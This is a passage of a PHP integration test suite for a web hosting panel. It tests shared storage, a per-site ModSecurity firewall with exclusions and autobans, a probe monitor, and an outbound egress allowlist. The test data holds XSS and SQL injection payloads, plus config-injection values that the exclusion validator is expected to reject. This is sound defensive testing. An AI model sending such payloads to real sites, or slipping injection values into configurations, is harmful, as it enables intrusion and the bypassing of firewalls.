    assert_same('active', $dep['status'], (string) $dep['error'] . ' ' . (string) $db->scalar('SELECT log FROM deployment_nodes WHERE deployment_id = ?', [$dep['id']]));

    $siteDir = "{$nfs}/{$user}";
    assert_same('../network/storage', readlink("{$home}/shared/storage"), 'relative, so it resolves inside the SFTP chroot too');
    assert_same('../../network/public/uploads', readlink("{$home}/shared/public/uploads"));
    assert_true((new \ManageHost\Provisioning\NetworkBind(new TestSystem()))->bound($db->first('SELECT * FROM sites WHERE id = ?', [$site['id']]), $nfs), 'the site\'s storage folder is mounted at network/');
    assert_same('keep me', file_get_contents("{$home}/current/storage/user-upload.txt"), 'existing data copied across and reachable from the release');
    assert_same('PNG', file_get_contents("{$home}/current/public/uploads/logo.png"));
    assert_true((bool) glob("{$home}/shared/.local-storage-*"), 'local copy kept as a backup');
    assert_same(['0711', '0700', '0755'], array_map(fn ($p) => substr(sprintf('%o', fileperms($p)), -4), [$siteDir, "{$siteDir}/storage", "{$siteDir}/public/uploads"]));
    assert_same('0644', substr(sprintf('%o', fileperms("{$siteDir}/public/uploads/logo.png")), -4), 'public files readable by nginx over NFS');
    assert_same('', trim((string) shell_exec("find {$siteDir} ! -uid " . (100000 + (int) $site['id']) . ' | head -3')), 'every file on the share belongs to the site user: root never wrote there');

    // Later deploys keep using it.
    $deploys->deploy($db->first('SELECT * FROM sites WHERE id = ?', [$site['id']]), null);
    Itest::work();
    assert_same('active', $db->scalar('SELECT status FROM deployments WHERE site_id = ? ORDER BY id DESC LIMIT 1', [$site['id']]));
    assert_same('keep me', file_get_contents("{$home}/current/storage/user-upload.txt"));
    assert_throws(\ManageHost\Core\ValidationException::class, fn () => $deploys->configure($db->first('SELECT * FROM sites WHERE id = ?', [$site['id']]), ['shared_storage' => 'local'] + $settings()), 'no silent move back');

    // Backups now include shared files, read through the links as the site user.
    $manager = \ManageHost\Backup\BackupManager::fromConfig($db, new TestSystem());
    $archive = '/srv/mh-test/shared-test.tar.gz';
    (fn () => $this->archiveShared($site, $archive))->call($manager);
    $list = (string) shell_exec('tar -tzf ' . escapeshellarg($archive));
    assert_true(str_contains($list, 'shared/storage/user-upload.txt') && str_contains($list, 'shared/public/uploads/logo.png'), $list);
    assert_true(!str_contains($list, 'shared/.env') && !str_contains($list, '.local-'), 'no .env, no local leftovers');

    // Autoscaling and extra servers only use servers that have the storage mounted.
    $scaler = new \ManageHost\Provisioning\Autoscaler($db, Itest::$queue, new TestSystem());
    $site = $db->first('SELECT * FROM sites WHERE id = ?', [$site['id']]);
    $db->update('servers', ['autoscale_pool' => 1, 'last_seen_at' => gmdate('Y-m-d H:i:s'), 'load1' => 0.1, 'shared_storage_path' => null, 'shared_storage_ok' => null], 'id IN (2, 3)');
    assert_same(null, $scaler->pickServer($site, [1]));
    $db->update('servers', ['shared_storage_path' => $nfs, 'shared_storage_ok' => 1], 'id = 3');
    assert_same(3, $scaler->pickServer($site, [1]));
    assert_throws(\ManageHost\Provisioning\ProvisioningException::class, fn () => (new \ManageHost\Provisioning\Clusters($db, Itest::$queue, new TestSystem(), Itest::$cf->client()))->addPlacement((int) $site['id'], 2, null), 'server 2 has no storage');
});

test('integration: the WAF inspects requests per site (detect, block, exclusions), records events and bans repeat offenders', function () {
    $db = Itest::$db;
    if (!\ManageHost\Provisioning\Waf::available()) {
        throw new TestFailure('ModSecurity is not installed here (apt-get install libnginx-mod-http-modsecurity modsecurity-crs)');
    }
    $site = $db->first("SELECT * FROM sites WHERE domain = 'bob-app.test'");
    $id = (int) $site['id'];
    $vhost = static fn () => (string) file_get_contents('/etc/nginx/managehost/sites/bob-app.test.conf');
    $rules = static fn () => (string) @file_get_contents('/etc/managehost-waf/sites/bob-app.test.conf');
    assert_same('detect', $site['waf_mode'], 'new sites start in detect mode');
    assert_true(str_contains($vhost(), 'modsecurity on;') && str_contains($rules(), 'SecRuleEngine DetectionOnly'), 'every site already has it: ' . $vhost());

    // Real requests through nginx (origin pulls off so curl needs no client certificate).
    $db->update('zones', ['aop_enabled' => 0], 'id = ?', [$site['zone_id']]);
    $waf = new \ManageHost\Services\WafService($db, Itest::$queue);
    $apply = function () use ($db, $id) {
        $job = Itest::work();
        assert_same('done', $job['status'], (string) $job['log']);
        exec('nginx -t -q 2>&1', $o, $code);
        assert_same(0, $code, implode("\n", $o));
        exec('(pgrep -x nginx >/dev/null && nginx -s reload || nginx) 2>&1', $o);
        usleep(600000);
        return $db->first('SELECT * FROM sites WHERE id = ?', [$id]);
    };
    $get = static function (string $path, string $method = 'GET', string $body = '', string $type = ''): int {
        $ch = curl_init('https://bob-app.test' . $path);
        curl_setopt_array($ch, [CURLOPT_RESOLVE => ['bob-app.test:443:127.0.0.1'], CURLOPT_NOPROXY => '*', CURLOPT_SSL_VERIFYPEER => false, CURLOPT_SSL_VERIFYHOST => 0,
            CURLOPT_RETURNTRANSFER => true, CURLOPT_CUSTOMREQUEST => $method, CURLOPT_USERAGENT => 'itest-agent/1.0', CURLOPT_TIMEOUT => 10]
            + ($body !== '' ? [CURLOPT_POSTFIELDS => $body, CURLOPT_HTTPHEADER => ["Content-Type: {$type}"]] : []));
        curl_exec($ch);
        $code = (int) curl_getinfo($ch, CURLINFO_RESPONSE_CODE);
        curl_close($ch);
        return $code;
    };
    $collect = static function () use ($db) {
        usleep(500000); // let nginx finish writing the audit log
        return (new \ManageHost\Provisioning\WafEvents($db))->collect(1);
    };
    assert_same([1], array_map('intval', array_column($db->all('SELECT server_id FROM site_placements WHERE site_id = ?', [$id]), 'server_id')));
    (new \ManageHost\Services\Placements($db))->fanOut(Itest::$queue, $id, 'site.vhost', [], null);
    $site = $apply();
    $collect(); // first run starts at the end of the log
    $xss = '/robots.txt?q=%3Cscript%3Ealert(1)%3C%2Fscript%3E';
    $sqli = '/api/items?id=1%27%20OR%201=1--';

    try {
        // Detect: logged, never blocked.
        assert_true($get($xss) !== 403, 'detect mode lets it through');
        $collect();
        $ev = $db->first('SELECT * FROM waf_events WHERE site_id = ? ORDER BY id DESC LIMIT 1', [$id]);
        assert_true($ev !== null, 'detected request recorded');
        assert_same(['detected', '127.0.0.1', 'GET', 'itest-agent/1.0'], [$ev['action'], $ev['client_ip'], $ev['method'], $ev['user_agent']]);
        assert_true(str_contains((string) $ev['rule_ids'], '941100') && (int) $ev['score'] >= 5, (string) $ev['rule_ids']);
        assert_true(!str_contains((string) $ev['messages'], 'Cookie'), 'no headers stored');
        assert_same(1, (int) $db->scalar('SELECT SUM(waf_detected) FROM site_metrics WHERE site_id = ?', [$id]));

        // Block: attacks refused, normal requests and API methods untouched.
        $waf->saveSettings($site, 'block', 1, 5, true, null);
        $site = $apply();
        assert_true(str_contains($rules(), 'SecRuleEngine On'));
        assert_same(403, $get($xss));
        assert_same(403, $get($sqli));
        assert_true($get('/robots.txt?q=hello+world') !== 403, 'ordinary request passes');
        assert_true($get('/api/items/7', 'DELETE') !== 403, 'DELETE allowed (the CRS default would refuse it)');
        assert_true($get('/api/items', 'POST', '{"name":"Widget","tags":["a","b"]}', 'application/json') !== 403, 'JSON body parsed and passes');
        assert_same(403, $get('/api/items', 'POST', '{"name":"<script>alert(document.cookie)</script>"}', 'application/json'), 'attack inside a JSON body');
        $collect();
        assert_same(3, (int) $db->scalar("SELECT COUNT(*) FROM waf_events WHERE site_id = ? AND action = 'blocked'", [$id]));
        assert_same(403, (int) $db->scalar("SELECT status FROM waf_events WHERE site_id = ? AND action = 'blocked' ORDER BY id DESC LIMIT 1", [$id]));

        // Exclusions: everywhere, by path, by field; validated before they reach the config.
        assert_throws(\ManageHost\Core\ValidationException::class, fn () => $waf->addExclusion($site, '942100"', '', '', '', null));
        assert_throws(\ManageHost\Core\ValidationException::class, fn () => $waf->addExclusion($site, '942100', '/api" ; deny', '', '', null));
        assert_throws(\ManageHost\Core\ValidationException::class, fn () => $waf->addExclusion($site, '942100', '', 'ARGS:x;ctl:ruleEngine=Off', '', null));
        $waf->addExclusion($site, '942100', '/api/', '', 'reporting API takes raw SQL filters', null);
        $site = $apply();
        assert_true($get($sqli) !== 403, 'excluded under /api/');
        assert_same(403, $get('/other?id=1%27%20OR%201=1--'), 'still blocked elsewhere');
        $waf->addExclusion($site, '941100', '', 'ARGS:bio', '', null);
        $waf->addExclusion($site, '941000-941999', '/editor/', '', 'rich-text editor', null);
        $site = $apply();
        assert_true($get('/editor/save?content=%3Cscript%3Ealert(1)%3C%2Fscript%3E') !== 403, 'XSS rules off for the editor');
        assert_same(403, $get($xss), '...but nowhere else');
        // Limited to some actions of one script: the parameter decides, and only when it appears once.
        $waf->addExclusion($site, 'attack-xss, attack-sqli', '/api.php?a=send,draft', 'ARGS:json.html', 'email editor', null);
        $site = $apply();
        assert_same('attack-xss,attack-sqli', $db->scalar("SELECT rule_ids FROM waf_exclusions WHERE site_id = ? AND note = 'email editor'", [$id]));
        $html = '{"html":"<p>Hi</p><script>alert(document.cookie)</script> UNION SELECT 1"}';
        assert_true($get('/api.php?a=send', 'POST', $html, 'application/json') !== 403, 'excluded for a=send');
        assert_true($get('/api.php?a=draft', 'POST', $html, 'application/json') !== 403, 'and a=draft');
        assert_same(403, $get('/api.php?a=book/save', 'POST', $html, 'application/json'), 'not for another action');
        assert_same(403, $get('/api.php?a=send&a=book/save', 'POST', $html, 'application/json'), 'not when the action is sent twice');
        assert_same(403, $get('/api.php?a=send', 'POST', '{"to":"<script>alert(document.cookie)</script>"}', 'application/json'), 'not for other fields');
        assert_same(403, $get('/other.php?a=send', 'POST', $html, 'application/json'), 'not for another script');

        // Paranoia and threshold are per site.
        $mild = '/robots.txt?a=%22hello%22%3B%28%29%7B%7D%27%27%27';
        assert_true($get($mild) !== 403, 'PL1 allows it');
        $waf->saveSettings($site, 'block', 3, 5, true, null);
        $site = $apply();
        assert_same(403, $get($mild), 'PL3 blocks it');
        $waf->saveSettings($site, 'block', 1, 100, true, null);
        $site = $apply();
        assert_true($get('/other?id=1%27%20OR%201=1--') !== 403, 'a high threshold lets single matches through');

        // Off: no inspection, no config.
        $waf->saveSettings($site, 'off', 1, 5, true, null);
        $site = $apply();
        assert_true(!str_contains($vhost(), 'modsecurity') && !is_file('/etc/managehost-waf/sites/bob-app.test.conf'));
        assert_true($get($xss) !== 403);

        // The panel view.
        $o = $waf->overview($site);
        assert_true($o['totals']['blocked'] >= 3 && $o['rules'] !== [], json_encode($o));
        assert_same(['127.0.0.1'], array_column($o['ips'], 'client_ip'));

        // Repeat offenders are banned at Cloudflare; private, allowlisted and detect-mode sources are not.
        $now = time();
        $insert = function (string $ip, int $n, int $siteId) use ($db, $now) {
            for ($i = 0; $i < $n; $i++) {
                $db->insert('waf_events', ['site_id' => $siteId, 'server_id' => 1, 'occurred_at' => gmdate('Y-m-d H:i:s', $now - 60), 'unique_id' => "t-{$ip}-{$siteId}-{$i}",
                    'action' => 'blocked', 'client_ip' => $ip, 'method' => 'GET', 'uri' => '/x', 'status' => 403, 'score' => 10, 'rule_ids' => '942100', 'user_agent' => 'sqlmap']);
            }
        };
        $db->update('sites', ['waf_mode' => 'block'], 'id = ?', [$id]);
        $insert('198.51.100.77', 25, $id);
        $insert('198.51.100.78', 5, $id);
        $fw = new \ManageHost\Security\Firewall($db, Itest::$cf->client());
        assert_same(['198.51.100.77'], $waf->autoban($fw, $now));
        $ban = $db->first("SELECT * FROM blocked_ips WHERE ip = '198.51.100.77'");
        assert_same('waf', $ban['source']);
        assert_true($ban['expires_at'] !== null && str_contains((string) $ban['reason'], '942100'), (string) $ban['reason']);
        assert_true(in_array('198.51.100.77', array_column(array_values(current(Itest::$cf->listItems) ?: []), 'ip'), true), 'on the Cloudflare list');
        assert_same([], $waf->autoban($fw, $now), 'not banned twice');
        $insert('198.51.100.79', 25, $id);
        $db->update('sites', ['waf_autoban' => 0], 'id = ?', [$id]);
        assert_same([], $waf->autoban($fw, $now), 'the site opted out');
        $fw->unban('198.51.100.77');
    } finally {
        exec('nginx -s stop 2>/dev/null');
        $db->update('zones', ['aop_enabled' => 1], 'id = ?', [$site['zone_id']]);
    }
});

test('integration: a live firewall test goes through the site\'s real nginx and ModSecurity, shows every rule and field, and is never counted as an attack', function () {
    $db = Itest::$db;
    $site = $db->first("SELECT * FROM sites WHERE domain = 'bob-app.test'");
    $id = (int) $site['id'];
    $before = ['waf_mode' => $site['waf_mode'], 'waf_paranoia' => $site['waf_paranoia'], 'waf_threshold' => $site['waf_threshold'], 'waf_autoban' => $site['waf_autoban']];
    $waf = new \ManageHost\Services\WafService($db, Itest::$queue);
    $vhost = static fn () => (string) file_get_contents('/etc/nginx/managehost/sites/bob-app.test.conf');
    $apply = function () use ($db, $id) {
        $job = Itest::work();
        assert_same('done', $job['status'], (string) $job['log']);
        exec('(pgrep -x nginx >/dev/null && nginx -s reload || nginx) 2>&1', $o);
        usleep(600000);
        return $db->first('SELECT * FROM sites WHERE id = ?', [$id]);
    };
    $run = function (string $method, string $path, string $type = '', string $body = '', string $headers = '') use ($waf, $db, $id) {
        $site = $db->first('SELECT * FROM sites WHERE id = ?', [$id]);
        $testId = $waf->startTest($site, $method, $path, $type, $body, $headers, null);
        $job = Itest::work();
        assert_same(['site.waf_test', 'done', 1], [$job['type'], $job['status'], (int) $job['server_id']], (string) $job['log']);
        $t = $waf->test($site, $testId);
        assert_same('done', $t['status'], (string) $t['error']);
        return $t;
    };
    $ids = static fn (array $t) => array_column($t['rules'], 'id');
    $events = static fn () => (int) $db->scalar('SELECT COUNT(*) FROM waf_events WHERE site_id = ?', [$id]);

    try {
        $waf->saveSettings($site, 'block', 1, 5, false, null);
        $site = $apply();
        assert_true(str_contains($vhost(), 'listen 127.0.0.1:8781;') && str_contains($vhost(), 'id:10990'), $vhost());
        (new \ManageHost\Provisioning\WafEvents($db))->collect(1);
        $seen = $events();

        // An attack: blocked, with each rule, the field it matched and the score.
        $t = $run('GET', '/search?q=%3Cscript%3Ealert(document.cookie)%3C%2Fscript%3E');
        assert_same(['blocked', 403, 'block', 5], [$t['verdict'], (int) $t['http_status'], $t['mode'], (int) $t['threshold']]);
        assert_true(in_array(941100, $ids($t), true) && (int) $t['score'] >= 10, json_encode($t['rules']));
        $rule = $t['rules'][array_search(941110, $ids($t), true)] ?? $t['rules'][0];
        assert_same(['ARGS:q'], $rule['fields'], json_encode($rule));
        assert_same('/search', $t['path_only']);

        // Ordinary requests: allowed, no rules. Headers and bodies are sent as written.
        $t = $run('POST', '/api/items', 'json', '{"name":"Widget","price":9.99,"tags":["a","b"]}', 'Cookie: session=abc123');
        assert_same(['allowed', [], 0, 204], [$t['verdict'], $t['rules'], (int) $t['score'], (int) $t['http_status']]);
        $t = $run('POST', '/contact', 'form', 'name=Sam&message=%3Cb%20onmouseover%3Dalert(1)%3Ehi%3C%2Fb%3E');
        assert_same('blocked', $t['verdict']);
        assert_true(in_array('ARGS:message', array_merge(...array_column($t['rules'], 'fields')), true), json_encode($t['rules']));

        // The site's own exclusions apply: the field the test named, on the path it named.
        $waf->addExclusion($site, 'attack-xss', '/contact', 'ARGS:message', 'rich text', null);
        $site = $apply();
        $t = $run('POST', '/contact', 'form', 'name=Sam&message=%3Cb%20onmouseover%3Dalert(1)%3Ehi%3C%2Fb%3E');
        assert_same('allowed', $t['verdict'], json_encode($t['rules']));
        assert_same('blocked', $run('POST', '/contact', 'form', 'name=%3Cb%20onmouseover%3Dalert(1)%3E&message=hi')['verdict'], 'other fields still checked');

        // Detect mode: over the threshold, but let through.
        $waf->saveSettings($site, 'detect', 1, 5, false, null);
        $site = $apply();
        $t = $run('GET', "/items?id=1'%20OR%20'1'='1");
        assert_same(['would_block', 'detect', 204], [$t['verdict'], $t['mode'], (int) $t['http_status']]);
        // Paranoia level 2 rules count towards the score once the site raises it.
        $quiet = '/search?q=%22hello%22%3B%28%29%7B%7D%27%27%27';
        $low = $run('GET', $quiet);
        $waf->saveSettings($site, 'detect', 3, 5, false, null);
        $site = $apply();
        assert_true((int) $run('GET', $quiet)['score'] > (int) $low['score'], 'stricter paranoia, higher score');

        // Tests never become events, bans or traffic, and the site's real access log never sees them.
        $access = (string) @file_get_contents(\ManageHost\Provisioning\Paths::siteHome((string) $site['system_user']) . '/logs/access.log');
        (new \ManageHost\Provisioning\WafEvents($db))->collect(1);
        assert_same($seen, $events(), 'not counted as attacks');
        assert_true(!str_contains($access, '/contact'), 'not in the access log');

        // An older vhost without the entrance gets one on the first test.
        file_put_contents('/etc/nginx/managehost/sites/bob-app.test.conf', preg_replace('/\n# Live firewall tests.*\z/s', "\n", $vhost()));
        exec('nginx -s reload');
        usleep(400000);
        assert_true(!str_contains($vhost(), '8781'));
        assert_same('would_block', $run('GET', '/search?q=%3Cscript%3Ealert(1)%3C%2Fscript%3E')['verdict']);
        assert_true(str_contains($vhost(), 'listen 127.0.0.1:8781;'));

        // Nothing to test when the firewall is off.
        $waf->saveSettings($site, 'off', 1, 5, false, null);
        $site = $apply();
        assert_true(!str_contains($vhost(), '8781'), 'no entrance without a firewall');
        assert_throws(\ManageHost\Core\ValidationException::class, fn () => $waf->startTest($site, 'GET', '/', '', '', '', null));
    } finally {
        $db->query("DELETE FROM waf_exclusions WHERE site_id = ? AND note = 'rich text'", [$id]);
        $db->update('sites', $before, 'id = ?', [$id]);
        exec('nginx -s stop 2>/dev/null');
    }
});

test('integration: the probe monitor gets a JSON line per request, records alerts, throttles in enforce mode and bans at the edge', function () {
    $db = Itest::$db;
    $site = $db->first("SELECT * FROM sites WHERE domain = 'bob-app.test'");
    $id = (int) $site['id'];
    assert_same('observe', $site['probe_mode'], 'sites start observing');
    $saved = \ManageHost\Core\Config::all();
    $tmp = sys_get_temp_dir() . '/mh-probe-it-' . bin2hex(random_bytes(3));
    mkdir($tmp);
    \ManageHost\Core\Config::set(\ManageHost\Core\Config::merge($saved, ['paths' => ['probe_settings' => "{$tmp}/probe.json"], 'firewall' => ['allowlist' => ['81.2.69.250']]]));
    $db->update('zones', ['aop_enabled' => 0], 'id = ?', [$site['zone_id']]);
    $log = '/var/log/managehost-probe/requests.jsonl';
    $alerts = '/var/log/managehost-probe/alerts.jsonl';
    @unlink($log);
    file_put_contents($alerts, '');
    $state = "{$tmp}/state.json";
    $monitor = new \ManageHost\Provisioning\ProbeMonitor($db, new TestSystem());
    $get = static function (string $path): int {
        $ch = curl_init('https://bob-app.test' . $path);
        curl_setopt_array($ch, [CURLOPT_RESOLVE => ['bob-app.test:443:127.0.0.1'], CURLOPT_NOPROXY => '*', CURLOPT_SSL_VERIFYPEER => false, CURLOPT_SSL_VERIFYHOST => 0,
            CURLOPT_RETURNTRANSFER => true, CURLOPT_USERAGENT => 'itest "probe" agent', CURLOPT_TIMEOUT => 10]);
        curl_exec($ch);
        $code = (int) curl_getinfo($ch, CURLINFO_RESPONSE_CODE);
        curl_close($ch);
        return $code;
    };
    try {
        (new \ManageHost\Services\Placements($db))->fanOut(Itest::$queue, $id, 'site.vhost', [], null);
        $job = Itest::work();
        assert_same('done', $job['status'], (string) $job['log']);
        $vhost = (string) file_get_contents('/etc/nginx/managehost/sites/bob-app.test.conf');
        assert_true(str_contains($vhost, "access_log {$log} managehost_probe;"), $vhost);
        exec('(pgrep -x nginx >/dev/null && nginx -s reload || nginx) 2>&1', $o);
        usleep(600000);

        // nginx writes one valid JSON line per request, escaped.
        $get('/hello?q=%22x%22');   // robots.txt and assets have access logging off
        $get('/nope/.env');
        usleep(300000);
        $lines = array_map(static fn ($l) => json_decode($l, true), file($log, FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES) ?: []);
        assert_same(2, count($lines), (string) @file_get_contents($log));
        assert_same('bob-app.test', $lines[0]['site']);
        assert_same('127.0.0.1', $lines[0]['ip']);
        assert_same('/hello?q=%22x%22', $lines[0]['uri']);
        assert_same('itest "probe" agent', $lines[0]['ua']);
        assert_true(is_int($lines[1]['status']) && $lines[1]['status'] >= 400, json_encode($lines[1]));
        assert_true(is_float($lines[1]['ts']) || is_int($lines[1]['ts']), json_encode($lines[1]));

        // Observe: alerts recorded, nothing throttled. The settings file lists the site.
        $alert = static fn (string $ip, string $tier, float $score, string $siteName = 'bob-app.test') => json_encode(['ts' => gmdate('c'), 'site' => $siteName, 'ip' => $ip, 'score' => $score,
            'recommended_tier' => $tier, 'events' => 24, 'unique_paths' => 18, 'unique_signatures' => 20, 'waf_rule_ids' => ['942100'], 'reasons' => ['endpoint_enumeration(18/24)', 'ua_rotation(count=5)']]) . "\n";
        file_put_contents($alerts, $alert('81.2.69.7', 'challenge_or_throttle', 5.5) . $alert('81.2.69.8', 'ban', 9, 'www.bob-app.test') . $alert('81.2.69.9', 'ban', 9, 'not-here.test') . '{"half', FILE_APPEND);
        $r = $monitor->collect(1, null, $state);
        assert_same(['alerts' => 2, 'throttled' => 0], $r);
        $rows = $db->all('SELECT * FROM probe_alerts WHERE site_id = ? ORDER BY id', [$id]);
        assert_same(['observed', 'observed'], array_column($rows, 'action'));
        assert_same(['observe', 'observe'], array_column($rows, 'mode'));
        assert_same('942100', $rows[0]['waf_rule_ids']);
        $settings = json_decode((string) file_get_contents("{$tmp}/probe.json"), true);
        assert_same('observe', $settings['sites']['bob-app.test']);
        assert_true(in_array('81.2.69.250', $settings['allowlist'], true));
        assert_same(['alerts' => 0, 'throttled' => 0], $monitor->collect(1, null, $state), 'each alert collected once');
        $fw = new \ManageHost\Security\Firewall($db, Itest::$cf->client());
        assert_same([], $monitor->enforce($fw), 'observe mode never bans');

        // Enforce: throttled on this server; the ban tier is banned at the edge; protected addresses are left alone.
        $db->update('sites', ['probe_mode' => 'enforce'], 'id = ?', [$id]);
        file_put_contents($alerts, '"}' . "\n" . $alert('81.2.69.10', 'challenge_or_throttle', 5.0) . $alert('81.2.69.11', 'ban', 8.5) . $alert('81.2.69.250', 'ban', 8.5), FILE_APPEND);
        $r = $monitor->collect(1, null, $state);
        assert_same(['alerts' => 3, 'throttled' => 2], $r);
        $map = (string) file_get_contents('/etc/nginx/managehost/probe-throttle.map');
        assert_true(str_contains($map, '"bob-app.test|81.2.69.10" "bob-app.test|81.2.69.10";') && str_contains($map, 'bob-app.test|81.2.69.11'), $map);
        assert_same('protected', $db->scalar("SELECT action FROM probe_alerts WHERE client_ip = '81.2.69.250'"));
        assert_same(['81.2.69.11'], $monitor->enforce($fw));
        $ban = $db->first("SELECT * FROM blocked_ips WHERE ip = '81.2.69.11'");
        assert_same('probe', $ban['source']);
        assert_true($ban['expires_at'] !== null && str_contains((string) $ban['reason'], 'bob-app.test'), (string) $ban['reason']);
        assert_same('banned', $db->scalar("SELECT action FROM probe_alerts WHERE client_ip = '81.2.69.11'"));
        assert_same([], $monitor->enforce($fw), 'banned once');
        $fw->unban('81.2.69.11');

        // The throttle really limits that address on that site (127.0.0.1 stands in: protected addresses are never added for real).
        file_put_contents('/etc/nginx/managehost/probe-throttle.map', "\"bob-app.test|127.0.0.1\" \"bob-app.test|127.0.0.1\";\n");
        exec('nginx -t -q 2>&1 && nginx -s reload', $o, $code);
        assert_same(0, $code, implode("\n", $o));
        usleep(600000);
        $codes = [];
        for ($i = 0; $i < 16; $i++) {
            $codes[] = $get('/robots.txt');
        }
        assert_true(in_array(429, $codes, true) && $codes[0] !== 429, implode(',', $codes));

        // Throttles end when the site stops enforcing; the map is rewritten and nginx reloaded.
        $db->update('sites', ['probe_mode' => 'observe'], 'id = ?', [$id]);
        $monitor->collect(1, null, $state);
        assert_true(!str_contains((string) file_get_contents('/etc/nginx/managehost/probe-throttle.map'), '81.2.69'), 'throttles dropped');

        // Observing sites ban nothing, except slow repeated probing: a week, from any watched site.
        $slow = json_encode(['ts' => gmdate('c'), 'site' => 'bob-app.test', 'ip' => '81.2.69.12', 'score' => 7.0, 'recommended_tier' => 'ban', 'events' => 12, 'unique_paths' => 1,
            'unique_signatures' => 0, 'waf_rule_ids' => [], 'reasons' => ['slow_repeat_probing(errors=12,hours=6,sites=1)']]) . "\n";
        file_put_contents($alerts, $slow, FILE_APPEND);
        assert_same(['alerts' => 1, 'throttled' => 0], $monitor->collect(1, null, $state));
        assert_same(['81.2.69.12'], $monitor->enforce($fw), 'slow probing is banned while observing');
        $ban = $db->first("SELECT * FROM blocked_ips WHERE ip = '81.2.69.12'");
        assert_true(strtotime($ban['expires_at'] . ' UTC') > time() + 6 * 86400 && str_contains((string) $ban['reason'], 'slow repeated probing'), json_encode($ban));
        $fw->unban('81.2.69.12');

        // Trap hits (decoy paths, or an AI attack agent's user agent) too: a week, while observing.
        $trap = json_encode(['ts' => gmdate('c'), 'site' => 'bob-app.test', 'ip' => '81.2.69.13', 'score' => 9.0, 'recommended_tier' => 'ban', 'events' => 2, 'unique_paths' => 2,
            'unique_signatures' => 0, 'waf_rule_ids' => [], 'reasons' => ['trap_paths(n=2: /swagger.json, /zzz-nonexistent-xyz123)']]) . "\n";
        file_put_contents($alerts, $trap, FILE_APPEND);
        assert_same(['alerts' => 1, 'throttled' => 0], $monitor->collect(1, null, $state));
        assert_same(['81.2.69.13'], $monitor->enforce($fw), 'trap hits are banned while observing');
        $ban = $db->first("SELECT * FROM blocked_ips WHERE ip = '81.2.69.13'");
        assert_true(strtotime($ban['expires_at'] . ' UTC') > time() + 6 * 86400 && str_contains((string) $ban['reason'], 'AI attack agent caught by traps'), json_encode($ban));
        $fw->unban('81.2.69.13');

        $o = \ManageHost\Provisioning\ProbeMonitor::overview($db, $id);
        assert_same(7, $o['totals']['alerts']);
        assert_same(3, $o['totals']['banned']);
    } finally {
        exec('nginx -s stop 2>/dev/null');
        file_put_contents('/etc/nginx/managehost/probe-throttle.map', "# none\n");
        $db->update('sites', ['probe_mode' => 'observe'], 'id = ?', [$id]);
        $db->update('zones', ['aop_enabled' => 1], 'id = ?', [$site['zone_id']]);
        \ManageHost\Core\Config::set($saved);
        exec('rm -rf ' . escapeshellarg($tmp));
    }
});

test('integration: an outbound allowlist refuses and records what a site connects to outside it; builds are exempt', function () {
    if (!is_executable('/usr/sbin/nft')) {
        return;
    }
    $db = Itest::$db;
    $site = $db->first("SELECT * FROM sites WHERE domain = 'bob-app.test'");
    $id = (int) $site['id'];
    $user = (string) $site['system_user'];
    $serverId = (int) $db->scalar('SELECT server_id FROM site_placements WHERE site_id = ? ORDER BY server_id LIMIT 1', [$id]);
    $saved = \ManageHost\Core\Config::all();
    $tmp = sys_get_temp_dir() . '/mh-egress-it-' . bin2hex(random_bytes(3));
    mkdir($tmp, 0755);
    // 198.51.100.0/24 (documentation range) on loopback stands in for "the internet": .1 is not allowed, .2 is.
    \ManageHost\Core\Config::set(\ManageHost\Core\Config::merge($saved, [
        'paths' => ['egress_rules' => "{$tmp}/egress.nft", 'egress_dns' => "{$tmp}/dns.conf", 'egress_logs' => $tmp, 'metrics_state' => $tmp],
        'egress' => ['always_allow' => ['198.51.100.2']],
    ]));
    exec('ip addr add 198.51.100.1/32 dev lo 2>&1; ip addr add 198.51.100.2/32 dev lo 2>&1');
    $listener = proc_open(['python3', '-c', 'import socket,threading
def serve(a):
    s=socket.socket(); s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1); s.bind((a,8099)); s.listen(16)
    while True:
        c,_=s.accept(); c.sendall(b"hi"); c.close()
for a in ("198.51.100.1","198.51.100.2"): threading.Thread(target=serve,args=(a,),daemon=True).start()
threading.Event().wait()'], [], $pipes);
    usleep(400000);
    // As the site's own user, the way its PHP and workers run; with the mh-egress group, the way builds run.
    $connect = static function (string $ip, bool $build = false) use ($user): string {
        $cmd = ['runuser', '-u', $user, ...($build ? \ManageHost\Provisioning\Egress::exemptRunuserArgs($user) : []), '--', 'python3', '-c',
            "import socket\ntry:\n s=socket.create_connection(('{$ip}',8099),timeout=3); print(s.recv(2).decode())\nexcept Exception as e: print(type(e).__name__)"];
        return trim((string) shell_exec(implode(' ', array_map('escapeshellarg', $cmd)) . ' 2>&1'));
    };
    $egress = new \ManageHost\Provisioning\Egress($db, new TestSystem());
    try {
        assert_same('hi', $connect('198.51.100.1'), 'off: the site connects anywhere');
        assert_same('', $egress->apply($serverId), 'nothing to do while no site uses one');

        $db->update('sites', ['egress_mode' => 'enforce', 'egress_services' => 'stripe,anthropic', 'egress_hosts' => "api.example.com"], 'id = ?', [$id]);
        $did = $egress->apply($serverId);
        assert_true(str_contains($did, 'rules loaded for 1 site'), $did);
        exec('nft list chain inet managehost_egress site' . $id . ' 2>&1', $chain);
        assert_true(str_contains(implode("\n", $chain), 'reject with tcp reset'), implode("\n", $chain));
        $boot = (string) file_get_contents("{$tmp}/egress.nft");
        assert_true(str_contains($boot, 'jump site' . $id) && !str_contains($boot, 'delete '), 'saved for boot');
        assert_true(str_contains((string) file_get_contents("{$tmp}/dns.conf"), "nftset=/stripe.com/4#inet#managehost_egress#a{$id}_4"));
        assert_true(!str_contains($egress->apply($serverId), 'rules loaded'), 'unchanged: rules not reloaded');

        assert_same('ConnectionRefusedError', $connect('198.51.100.1'), 'refused at once, not after a timeout');
        assert_same('hi', $connect('198.51.100.2'), 'the platform\'s own addresses stay reachable');
        assert_same('hi', $connect('198.51.100.1', true), 'builds and the console are exempt');
        assert_same(1, $egress->collect($serverId));
        $ev = $db->first('SELECT * FROM egress_events WHERE site_id = ?', [$id]);
        assert_same(['198.51.100.1', 8099, 'blocked', 'enforce'], [$ev['ip'], (int) $ev['port'], $ev['action'], $ev['mode']]);
        $connect('198.51.100.1');
        $egress->collect($serverId);
        assert_same(2, (int) $db->scalar('SELECT hits FROM egress_events WHERE id = ?', [$ev['id']]), 'counted, not duplicated');
        assert_same(1, count(\ManageHost\Provisioning\Egress::overview($db, $id)));

        $db->update('sites', ['egress_mode' => 'observe'], 'id = ?', [$id]);
        $egress->apply($serverId);
        assert_same('hi', $connect('198.51.100.1'), 'observe lets it through');
